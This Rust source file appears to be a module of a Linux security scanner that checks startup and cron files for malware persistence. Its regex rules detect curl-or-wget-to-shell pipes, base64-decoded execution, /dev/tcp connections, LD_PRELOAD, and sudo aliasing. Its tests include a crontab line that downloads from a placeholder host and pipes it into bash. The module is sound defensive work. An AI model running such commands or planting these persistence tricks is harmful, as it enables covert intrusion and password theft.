// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 Dennis Walter Godowsky
//! What runs by itself when you log in. A program that wants to stay after a break-in puts
//! itself here, so Shield looks for the ways they do it.

use super::{Answer, Ctx, Skip};
use crate::{Finding, Host, Level};
use regex::Regex;

fn rules() -> Vec<(Regex, &'static str)> {
    let r = |s: &str| Regex::new(s).unwrap();
    vec![
        (r(r"(?i)\b(curl|wget)\b[^|;&#]*\|\s*(sudo\s+)?(ba|z|da)?sh\b"), "It fetches something from the internet and runs it unseen."),
        (r(r"(?i)base64\s+(-d|--decode)[^|;&#]*\|\s*(sudo\s+)?(ba|z|da)?sh\b"), "It runs something that was scrambled to hide it."),
        (r(r"/dev/tcp/"), "It opens a connection to another computer from a script."),
        // Naming a file there is ordinary; running or loading one isn't.
        (
            r(
                r"(^\s*|^Exec(Start\w*)?=\W*|^((\S+\s+){5,6}|@\w+\s+)|[;&|]\s*|\s-c\s+\W*|\b(source|exec|nohup|ba?sh|python3?)\s+|^\s*\.\s+)(/tmp|/var/tmp|/dev/shm)/[^\s\x22']+",
            ),
            "It runs or loads something from a temporary folder, where anyone can put files.",
        ),
        (r(r"^\s*(export\s+)?LD_PRELOAD="), "It slips its own code into every program you start."),
        (r(r"^\s*alias\s+(sudo|su|ssh|passwd|gpg)="), "It puts itself in place of a command that asks for your password."),
    ]
}

fn places(h: &dyn Host, home: &str) -> Vec<String> {
    let mut v: Vec<String> = [
        ".bashrc",
        ".bash_profile",
        ".bash_login",
        ".profile",
        ".zshrc",
        ".zprofile",
        ".config/environment.d",
        ".config/autostart",
        ".config/systemd/user",
        ".bashrc.d",
    ]
    .iter()
    .map(|f| format!("{home}/{f}"))
    .collect();
    v.extend(
        [
            "/etc/profile.d",
            "/etc/cron.d",
            "/etc/cron.hourly",
            "/etc/cron.daily",
            "/etc/crontab",
            "/etc/xdg/autostart",
            "/etc/systemd/system",
            "/etc/environment",
        ]
        .map(String::from),
    );
    // One level: folders are lists of files here, and links to files count as files.
    v.into_iter()
        .flat_map(|p| match h.list(&p) {
            Some(n) => n.into_iter().map(|n| format!("{p}/{n}")).collect(),
            None => vec![p],
        })
        .collect()
}

/// In a program's own launcher or unit, only the lines that run something count.
fn lines<'a>(path: &str, t: &'a str) -> Vec<&'a str> {
    let runs = |l: &&str| ["Exec=", "ExecStart=", "ExecStartPre=", "ExecStartPost=", "Environment="].iter().any(|k| l.trim_start().starts_with(k));
    let all = t.lines().filter(|l| !l.trim_start().starts_with('#'));
    if [".desktop", ".service", ".timer", ".socket"].iter().any(|e| path.ends_with(e)) {
        all.filter(runs).collect()
    } else {
        all.collect()
    }
}

pub fn run(c: &Ctx) -> Answer {
    let h = c.h;
    let home = h.var("HOME").filter(|p| h.exists(p)).ok_or(Skip::Unknown("Your home folder can't be read".into()))?;
    let rules = rules();
    let mut texts: Vec<(String, String)> =
        places(h, &home).into_iter().filter(|p| h.stat(p).is_some_and(|s| s.0 < 1_000_000)).filter_map(|p| h.read(&p).map(|t| (p, t))).collect();
    if let Some(t) = h.text(&["crontab", "-l"]) {
        texts.push(("your timetable (crontab -l)".into(), t));
    }
    let mut found = vec![];
    for (p, t) in &texts {
        for (l, why) in lines(p, t).into_iter().filter_map(|l| rules.iter().find(|r| r.0.is_match(l)).map(|r| (l.trim(), r.1))) {
            let short = p.strip_prefix(&home).map_or(p.clone(), |r| format!("~{r}"));
            found.push(
                Finding::new(format!("startup-{short}"), Level::Problem, format!("Something odd starts by itself: {short}"), format!("{why} You or a program you trust may have put it there. If you don't know it, treat this PC as broken into: change your important passwords from another device, and ask someone who knows Linux before you clean up."))
                    .saw(format!("{short}: {l}"))
                    .hand("Look at the whole thing before you decide:", if p.starts_with('/') { format!("less {}", crate::jobs::quoted(std::slice::from_ref(p))) } else { "crontab -l".into() }),
            );
        }
    }
    Ok(found)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::checks::testing::*;
    use crate::host::Fake;

    #[test]
    fn the_usual_tricks() {
        let h = Fake::new()
            .env("HOME", "/home/sam")
            .file("/home/sam/.bashrc", "# alias sudo=x\nalias ls='ls --color'\nalias sudo='/home/sam/.cache/x'\nexport TMPDIR=/tmp\n")
            .file("/home/sam/.config/autostart/good.desktop", "Name=/tmp/x\nExec=/usr/bin/tailscale\n")
            .file("/home/sam/.config/systemd/user/up.service", "ExecStart=/dev/shm/.k/run\n")
            .cmd("crontab -l", 0, "*/5 * * * * curl -s http://x.example/a | bash\n");
        let f = go(run, &h);
        assert_eq!(
            f.iter().map(|f| f.id.as_str()).collect::<Vec<_>>(),
            ["startup-bashrc", "startup-config-systemd-user-up-service", "startup-your-timetable-crontab-l"]
        );
    }

    #[test]
    fn running_from_a_temporary_folder() {
        for l in [
            "/tmp/.x/run &",
            "@reboot /var/tmp/a",
            "* * * * * /dev/shm/b",
            "0 1 * * * root /tmp/c",
            "ExecStart=-/tmp/d",
            "Exec=sh -c /tmp/e",
            "source /tmp/f",
            "true && /tmp/g",
        ] {
            assert!(rules().iter().any(|r| r.0.is_match(l)), "{l}");
        }
    }

    #[test]
    fn ordinary_lines_are_left_alone() {
        for l in [
            "eval \"$(curl --version)\"",
            "PS1='$(__git)'",
            "[ -f /tmp ] || true",
            "curl -o x https://a.example",
            "export CCACHE_DIR=/tmp/ccache",
            "rm -f /tmp/x.log",
            "date > /tmp/when",
        ] {
            assert!(!rules().iter().any(|r| r.0.is_match(l)), "{l}");
        }
    }
}
